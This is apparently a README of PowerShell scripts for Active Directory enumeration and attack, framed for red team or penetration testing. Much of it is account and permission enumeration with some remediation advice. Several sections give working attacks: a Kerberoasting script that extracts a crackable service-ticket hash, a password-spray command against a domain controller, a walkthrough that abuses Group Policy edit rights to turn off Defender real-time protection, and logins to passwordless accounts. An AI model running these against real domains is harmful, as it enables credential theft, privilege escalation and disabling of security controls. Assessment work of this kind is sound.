# Active Directory PowerShell Scripts  

>Objective: Identify Active Directory Attack paths.  
>PowerShell Scripts to aid in Active directory enumeration and identifying high value objects or permissions.  
  
1. Potential weak accounts target by malicious actors with weak passwords
2. Notable AD User Accounts that have not change their passwords and did not logon since given date. - Dormant  
3. AD Groups
4. Accounts with SPN values kerberoastable from Active Directory.  
5. High value AD Computers  
6. User Behaviour Activity  
7. Current user permissions for all objects ACL  
8. Password Spray single password against list of usernames.  
9. LAPS Discovery
10. Workstation Resourcs
11. Abuse Group Policy Edit Permission on GPO.  
12. Password Not Required for login  

----  

>[YouTube Video: Hackers Evade Detection with PowerShell Obfuscation](https://youtu.be/t4rpsFt6n08?si=5T3hOLQl3RghwfsB)  
>[https://powershellforhackers.com/](https://powershellforhackers.com/)  
  
----  

<br><br><a href="https://www.buymeacoffee.com/botesjuan" target="_blank"><img src="https://cdn.buymeacoffee.com/buttons/v2/default-yellow.png" alt="Buy Me A Coffee" style="height: 60px !important;width: 217px !important;" ></a>
>Thanks too all for your support by buying me ***coffee***, thanks you so much `\o/`  
  
----  
 
## 1. Potential Weak Targets  

>PowerShell active directory script to Identify accounts targeted by malicious actors that gain internal network access:
* Enabled accounts  
* Account created over 2 years ago  
* password last set older than 1 year  
* password never expires flag enabled  
* passwords in user description field  

>Remediation:  
* change to use strong complex passwords
* AD user Account with no recent logon history for last 6 months must be disabled
* Cleanup by removing all group membership and permissions  

>Get list all domain users and use as input:

```
Get-ADUser -Filter * -Properties SamAccountName | Select-Object -ExpandProperty SamAccountName | Out-File -FilePath C:\temp\usernames.txt

Potential-weak-target-accounts.ps1
```  

>list users with description containing password string  

```powershell
$sensitivePatterns = "pass|pwd|login|cred|password|username|account|secret|key|auth|pw|psw|passw|passwd"

Get-ADUser -Filter * -Properties Description, SamAccountName, DisplayName, Enabled, PasswordLastSet | Where-Object {$_.Description -match $sensitivePatterns} | Select-Object @{Name="Username";Expression={$_.SamAccountName}}, @{Name="DisplayName";Expression={$_.DisplayName}}, @{Name="Description";Expression={$_.Description}}, @{Name="Enabled";Expression={$_.Enabled}}, @{Name="PasswordLastSet";Expression={$_.PasswordLastSet}} | Export-Csv -Path C:\temp\sensitive-user-description.csv -NoTypeInformation
```  

----  

## 2. Notable Dormant AD Users  

>PowerShell Script: `GET_ADUsers-Password_last_set_sinceDate1.ps1`  

>Provide number of days to calculate a date since password for user accounts in Active Directory was last changed and when last account logged on.

>Obtain the search base Distinguished name field "distinguishedName", value from active directory, using attribute editor in Active Directory Users and Computers MMC.

![AD Attribute Editor distinguishedName](/images/distinguishedName.png)

>Output from the PowerShell Script with random user account last logon date and last password set date to verify.  

![AD Account from data variable verify](/images/image003.png)

>This can be used during redteam or penetration test security assessment.  

----  

## 3. Status of AD Group Members  

>Get the status of group members in group for their last logon, enabled, description, password last set dates:

```PowerShell
# Define the Active Directory group name
$GroupName = "Group Finance Users SG"

# Define the output CSV file path
$OutputCSV = "D:\Temp\FinanceSG_Members.csv"

# Import the Active Directory module (ensure RSAT is installed)
Import-Module ActiveDirectory

# Get members of the AD group
$Members = Get-ADGroupMember -Identity $GroupName -Recursive | Where-Object { $_.objectClass -eq "user" }

# Retrieve user properties
$UserDetails = $Members | ForEach-Object {
    $User = Get-ADUser -Identity $_.SamAccountName -Properties SamAccountName, Description, Enabled, LastLogonDate, PasswordLastSet, PasswordNeverExpires, LastLogon, LastLogonTimestamp
    
    # Convert LastLogon and LastLogonTimestamp to readable date format
    $LastLogonReadable = if ($User.LastLogon -gt 0) { [datetime]::FromFileTime($User.LastLogon) } else { $null }
    $LastLogonTimestampReadable = if ($User.LastLogonTimestamp -gt 0) { [datetime]::FromFileTime($User.LastLogonTimestamp) } else { $null }

    # Construct output object
    [PSCustomObject]@{
        SamAccountName      = $User.SamAccountName
        Description         = $User.Description
        Enabled             = $User.Enabled
        LastLogonDate       = $User.LastLogonDate
        PasswordLastSet     = $User.PasswordLastSet
        PasswordNeverExpires= $User.PasswordNeverExpires
        LastLogon           = $LastLogonReadable
        LastLogonTimestamp  = $LastLogonTimestampReadable
    }
}

# Export to CSV
$UserDetails | Export-Csv -Path $OutputCSV -NoTypeInformation

Write-Output "Export completed: $OutputCSV"
```  

----  

## 4. Kerberoasting  

>PowerShell Script: `get-kerberoastable-user-info.ps1`  

>Get AD user accounts with SPN set and as result vulnerable to Kerberoasting attacks offline password cracking.  

```powershell
get-kerberoastable-user-info.ps1
Get-Content C:\temp\KerberoastingVulnerableAccounts.csv
```  

>living of the land with Powershell to extract the hash for user containing SPN:

```powershell
Add-Type -AssemblyName System.IdentityModel

$targetUser = "SCCMSQLAdmin"
$outputFile = "C:\temp\kerberoastable_user.txt"

# Get SPN
$searcher = [adsisearcher]"(&(samAccountName=$targetUser)(servicePrincipalName=*))"
$user = $searcher.FindOne()

if ($user) {
    $spn = $user.Properties.serviceprincipalname[0]
    $samAccountName = $user.Properties.samaccountname[0]
    
    # Extract domain from DN
    $dn = $user.Properties.distinguishedname[0]
    $domain = ($dn -replace '^.*?,DC=' -replace ',DC=','.').ToUpper()
    
    Write-Host "[+] User: $samAccountName" -ForegroundColor Green
    Write-Host "[+] Domain: $domain" -ForegroundColor Green
    Write-Host "[+] SPN: $spn" -ForegroundColor Green
    Write-Host "[*] Requesting ticket..." -ForegroundColor Cyan
    
    # Request ticket
    $ticket = New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList $spn
    $ticketBytes = $ticket.GetRequest()
    
    # Convert to hex string
    $ticketHex = -join ($ticketBytes | ForEach-Object { $_.ToString('X2') })
    
    # Parse the ticket structure to extract checksum and encrypted data
    # The ticket structure in hex needs to be parsed for etype 23 (RC4)
    
    # Look for the encryption type and encrypted data
    # For RC4-HMAC (etype 23), we need to find the encrypted part
    
    # Simple approach: Find the encrypted ticket portion
    # The checksum is typically 32 hex chars (16 bytes)
    # The rest is the encrypted data
    
    # Extract checksum (first 32 hex chars after the ticket header)
    # This is a simplified extraction - real parsing is more complex
    
    if ($ticketHex.Length -gt 64) {
        # Find the position after the initial headers
        # For etype 23, look for "A382" which indicates the encrypted part
        $encPos = $ticketHex.IndexOf("A382")
        
        if ($encPos -gt 0) {
            # Extract after the length encoding
            $remaining = $ticketHex.Substring($encPos + 8)
            
            # First 32 chars are checksum
            $checksum = $remaining.Substring(0, 32)
            # Rest is encrypted data
            $encData = $remaining.Substring(32)
            
            # Build proper hash
            $hash = "`$krb5tgs`$23`$*$samAccountName`$$domain`$$spn*`$$checksum`$$encData"
            
            # Save
            $hash | Out-File -FilePath $outputFile -Encoding ASCII -NoNewline
            
            Write-Host "[+] Hash saved to: $outputFile" -ForegroundColor Green
            Write-Host "[*] Crack with: hash cat -m 13100 $outputFile wordlist.txt" -ForegroundColor Cyan
        } else {
            Write-Host "[-] Could not parse ticket structure" -ForegroundColor Red
            Write-Host "[!] User:$targetUser" -ForegroundColor Yellow
        }
    }
} else {
    Write-Host "[-] User not found" -ForegroundColor Red
}
```  

----  

## 5. High Value Computes  

>Get list of AD computers where name contain string of possible crown jewels high value targets:  

```PowerShell
Get-ADComputer -Filter * -Properties LastLogonDate | 
    Where-Object { $_.Name -like "*hr*" } | 
    Select-Object Name, LastLogonDate | 
    Export-Csv -Path "D:\Support\servers\pay-servers-list-2025.csv" -NoTypeInformation -Force

```  

>List the results from CSV output: `Get-Content D:\Support\servers\pay-servers-list-2025.csv`  

>Get the local administrator members for each server AD computer that is active and enabled with last login in past 8 days:  

>Script: `Get-AD-Computer-Servers-Local-Administrator-Members.ps1`  

```PowerShell
# Output file
$outputFile = "D:\temp\Local_Administrators_on_servers_Report.csv"
$cutoffDate = (Get-Date).AddDays(-8)
$serverList = @()

# Step 1: Get server OS computers from AD
$serverList = Get-ADComputer -Filter {
    Enabled -eq $true -and
    OperatingSystem -like "*Server*"
} -Properties Name, OperatingSystem, LastLogonDate | Where-Object {
    $_.LastLogonDate -ne $null -and $_.LastLogonDate -ge $cutoffDate
}

$serverList.count

# Step 2: Create output structure
$result = @()

# Step 3: Loop through servers and query local administrators
foreach ($server in $serverList) {
    $computerName = $server.Name
	
    Write-Host "Checking local admins on: $computerName"

    try {
        $admins = Invoke-Command -ComputerName $computerName -ScriptBlock {
            try {
                $group = [ADSI]"WinNT://$env:COMPUTERNAME/Administrators,group"
                $members = @()
                $group.Members() | ForEach-Object {
                    $members += $_.GetType().InvokeMember("Name", 'GetProperty', $null, $_, $null)
                }
                return $members
            } catch {
                return @("Error: $_")
            }
        } -ErrorAction Stop

        foreach ($admin in $admins) {
            $result += [PSCustomObject]@{
                ComputerName = $computerName
                Administrator = $admin
            }
        }
    } catch {
        $result += [PSCustomObject]@{
            ComputerName = $computerName
            Administrator = "Connection Failed: $_"
        }
    }
}

# Step 4: Export results to CSV
$result | Export-Csv -Path $outputFile -NoTypeInformation
Write-Host "Report saved to $outputFile"
```  

----  

## 6. AD Account Activity  

>PowerShell Script: [AD-account-activity-status.ps1](https://github.com/botesjuan/Active-Directory-PowerShell-Scripts/blob/main/powershell-scripts/AD-account-activity-status.ps1)  

>Providing an input file of user accounts to report on their, LastLogonTimestamp, if Account Enabled, When Password Last Set, If Password is set to Never Expires and value of Description field.  

----  

## 7. Current user AD permissions on Objects  

>PowerShell Script: `Get-user-permissions-objects-ACL.ps1`  

>List the Active Directory objects that the currently logged-on user has write, modify, or full access permissions to edit.  

![acl-object-permissions.png](/images/acl-object-permissions.png)  

----  

## 8. Password Policy & Spray  

>AD accounts with weak or old passwords are a security risk to an organization,  
>as their passwords may not comply to latest domain password policy and has been dormant.  
>Malicious actors finding these accounts can use it to gain read access to Active Directory.  

>Get the AD Password Policy:  

```PowerShell
# Get the trusted domain name
$trustedDomain = [System.Environment]::GetEnvironmentVariable("USERDNSDOMAIN")

# Get password policy details for the trusted domain
$passwordPolicy = Get-ADDefaultDomainPasswordPolicy -Server $trustedDomain

# Display the password policy details
$passwordPolicy | Select-Object *
```  

![password-policy.png](/images/password-policy.png)  

>Attack using a password spray attack using nxc.  

```bash
nxc -t 1 smb domaincontroller.domain.internal -u userlist.txt -p password --continue-on-success
```  

>Above is nxc command to spray the password of password using list of possible Active Directory user accounts.  

----  

## 9. LAPS Enumeration  

>Local Administrator Password Service, Active Directory PowerShell script get values for all computers with LAPS settings:  

```PowerShell
Import-Module ActiveDirectory

Get-ADComputer -Filter * -Properties * |
ForEach-Object {
    $props = $_.PSObject.Properties |
        Where-Object { $_.Name -like '*laps*' }

    if ($props) {
        $expiration = $_.'msLAPS-PasswordExpirationTime'
        if ($expiration) {
            try {
                $readableTime = ([datetime]::FromFileTimeUtc($expiration)).ToString('yyyy-MM-dd HH:mm:ss')
            } catch {
                $readableTime = "InvalidTimeFormat"
            }
        } else {
            $readableTime = "NotSet"
        }

        [PSCustomObject]@{
            ComputerName          = $_.Name
            LAPS_Expiration       = $readableTime
            LAPS_Fields_Extracted = ($props | ForEach-Object { "$($_.Name)=$($_.Value)" }) -join "; "
        }
    }
} | Format-Table -Wrap -AutoSize
``` 

----  

## 10. Workstation Resource Enumeration  

>Get the memory, cpu and missing security patches for Windows workstation:  

```powershell
# Ensure script execution is allowed for the current user
Set-ExecutionPolicy -ExecutionPolicy RemoteSigned -Scope CurrentUser -Force
 
# Get system info
$serverName = $env:COMPUTERNAME
$dateTime = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
 
# CPU usage (%)
$cpuUsage = (Get-Counter '\Processor(_Total)\% Processor Time').CounterSamples.CookedValue
$cpuUsage = [math]::Round($cpuUsage, 2)
 
# Memory usage (%)
$mem = Get-CimInstance Win32_OperatingSystem
$memUsage = [math]::Round((($mem.TotalVisibleMemorySize - $mem.FreePhysicalMemory) / $mem.TotalVisibleMemorySize) * 100, 2)
 
# Operating System Info - systeminfo
$osName = $mem.Caption
$osVersion = $mem.Version
 
# Last Installed security windows patch  
$lastPatch = Get-HotFix | Sort-Object InstalledOn -Descending | Select-Object -First 1
$lastPatchDate = $lastPatch.InstalledOn
 
# Missing security pathces and Updates outstanding and not Installed
try {
    $missingUpdates = (New-Object -ComObject Microsoft.Update.Session).CreateUpdateSearcher().Search("IsInstalled=0").Updates | 
                      Select-Object -ExpandProperty Title
} catch {
    $missingUpdates = @("Unable to retrieve missing updates. Windows Update service may be disabled.")
}
 
# Print to shell
Write-Host "Server Name            : $serverName"
Write-Host "Date & Time            : $dateTime"
Write-Host "CPU Usage              : $cpuUsage %"
Write-Host "Memory Usage           : $memUsage %"
Write-Host "Operating System       : $osName ($osVersion)"
Write-Host "Last Patch Installed On: $lastPatchDate"
 
# Print missing updates
Write-Host "Missing Updates        :"
if ($missingUpdates.Count -eq 0) {
    Write-Host "  None"
} else {
    foreach ($update in $missingUpdates) {
        Write-Host "  - $update"
    }
}
```  

----  

## 11. GPO Edit Permission Abuse  

>Determine if you can edit Group Policy with user account that is known or compromised.  
>If that GPO controls Microsoft Defender real-time protection or is set higher level abuse it to disable antivirus protection.  

>If you have control of windows 11 workstation in domain install Group Policy Powershell module,  
>or add own computer to domain is compromised user can add new computers to the domain.  

```PowerShell
Add-WindowsCapability -Online -Name Rsat.GroupPolicy.Management.Tools~~~~0.0.1.0

Get-Module -ListAvailable GroupPolicy

Import-Module GroupPolicy

Get-GPO -All | Select-Object DisplayName, Id, CreationTime, ModificationTime, Owner

Get-GPO -All | Out-GridView
```  

>Run the following script to identify and enumeration group policy delegated permission in Active directory:  

```PowerShell
Import-Module GroupPolicy

# Get all GPOs
$gpos = Get-GPO -All

foreach ($gpo in $gpos) {
    Write-Host "`n========== $($gpo.DisplayName) =========="

    # Get all permissions
    $permissions = Get-GPPermission -Guid $gpo.Id -All

    foreach ($perm in $permissions) {
        # Show only permissions relevant to editing or full control
        if ($perm.Permission -in @("GpoEdit", "GpoEditDeleteModifySecurity")) {
            $name = $perm.Trustee.Name
            $sid = $perm.Trustee.Sid.Value
            $type = $perm.Trustee.Type

            Write-Host "Trustee: $name ($type) - SID: $sid - Permission: $($perm.Permission)"
        }
    }
}
```  

>Run the above script: `.\list_all_users_edit_GPO_permission.ps1`  

>The output example below shows the user `auser` have `GpoEdit` permissions on the GPO: `Microsoft Defender AD GPO`  

```PowerShell
========== Default Domain Policy ==========
Trustee: SYSTEM () - SID: S-1-5-18 - Permission: GpoEditDeleteModifySecurity

========== Microsoft Defender AD GPO ==========
Trustee: auser () - SID: S-1-5-21-1153563262-525900357-1151977077-1121 - Permission: GpoEdit
Trustee: Domain Admins () - SID: S-1-5-21-1153563262-525900357-1151977077-512 - Permission: GpoEditDeleteModifySecurity
Trustee: Enterprise Admins () - SID: S-1-5-21-1153563262-525900357-1151977077-519 - Permission: GpoEditDeleteModifySecurity
Trustee: SYSTEM () - SID: S-1-5-18 - Permission: GpoEditDeleteModifySecurity

========== Default Domain Controllers Policy ==========
Trustee: SYSTEM () - SID: S-1-5-18 - Permission: GpoEditDeleteModifySecurity

========== SeImpersonatePrivilege - AUser ==========
Trustee: Domain Admins () - SID: S-1-5-21-1153563262-525900357-1151977077-512 - Permission: GpoEditDeleteModifySecurity
Trustee: Enterprise Admins () - SID: S-1-5-21-1153563262-525900357-1151977077-519 - Permission: GpoEditDeleteModifySecurity
Trustee: SYSTEM () - SID: S-1-5-18 - Permission: GpoEditDeleteModifySecurity
```  

>Remote connect as the user with the dangerous permissions:   

```PowerShell
# Prompt: alternatively, store securely rather than plaintext
$SecurePass = ConvertTo-SecureString "P@ssw0rd" -AsPlainText -Force
$Cred = New-Object System.Management.Automation.PSCredential("LAB\auser", $SecurePass)
```  

Run the following scritp to set the GPO setting and disable Defender antivirus: `C:\tools\turn_off_real-time_protection_defender.ps1`  

```PowerShell
Import-Module GroupPolicy

Set-GPRegistryValue -Name "Microsoft Defender AD GPO" `
    -Key "HKLM\Software\Policies\Microsoft\Windows Defender\Real-Time Protection" `
    -ValueName "DisableRealtimeMonitoring" `
    -Type DWord `
    -Value 1

Write-Host "[+] Successfully set 'Turn off real-time protection' to Enabled."
```

Run the following scritp to set the GPO setting and disable Defender antivirus: `C:\tools\turn_off_real-time_protection_defender.ps1`  

![GPO_Dangerous_Permission_GpoEdit.png](/images/GPO_Dangerous_Permission_GpoEdit.png)  

----  

## 12. Password Not Required  

>PowerShell script to get Active Directory user enabled accounts in the domain that have the flag `PasswordNotRequired`  

```PowerShell
Import-Module ActiveDirectory

# Target domain
$Domain = "domain.local.lab"

Write-Host "Checking domain $Domain for enabled accounts with 'PasswordNotRequired' flag set..." -ForegroundColor Cyan

# Query AD users
$Users = Get-ADUser -Filter * -Server $Domain -Properties PasswordNotRequired, Enabled, SamAccountName, DisplayName | 
         Where-Object { $_.Enabled -eq $true -and $_.PasswordNotRequired -eq $true }

if ($Users) {
    Write-Host "`n[!] Found accounts with 'PasswordNotRequired' enabled:`n" -ForegroundColor Red
    $Users | Select-Object SamAccountName, DisplayName, Enabled, PasswordNotRequired | Format-Table -AutoSize

    # Optional: Export results
    $OutFile = ".\WeakAccounts_PasswordNotRequired.csv"
    $Users | Select-Object SamAccountName, DisplayName, Enabled, PasswordNotRequired |
             Export-Csv -Path $OutFile -NoTypeInformation
    Write-Host "`nResults exported to $OutFile" -ForegroundColor Yellow
}
else {
    Write-Host "`n[+] No enabled accounts found with 'PasswordNotRequired' set." -ForegroundColor Green
}
```  

>Abuse of these accounts with no password required is only possible if Domain Password policy is set to Minimum password length: 0    

```
netexec smb domain.local.lab -u WinstonV -p '' --pass-pol
impacket-smbclient WinstonV@domain.local.lab -no-pass
```
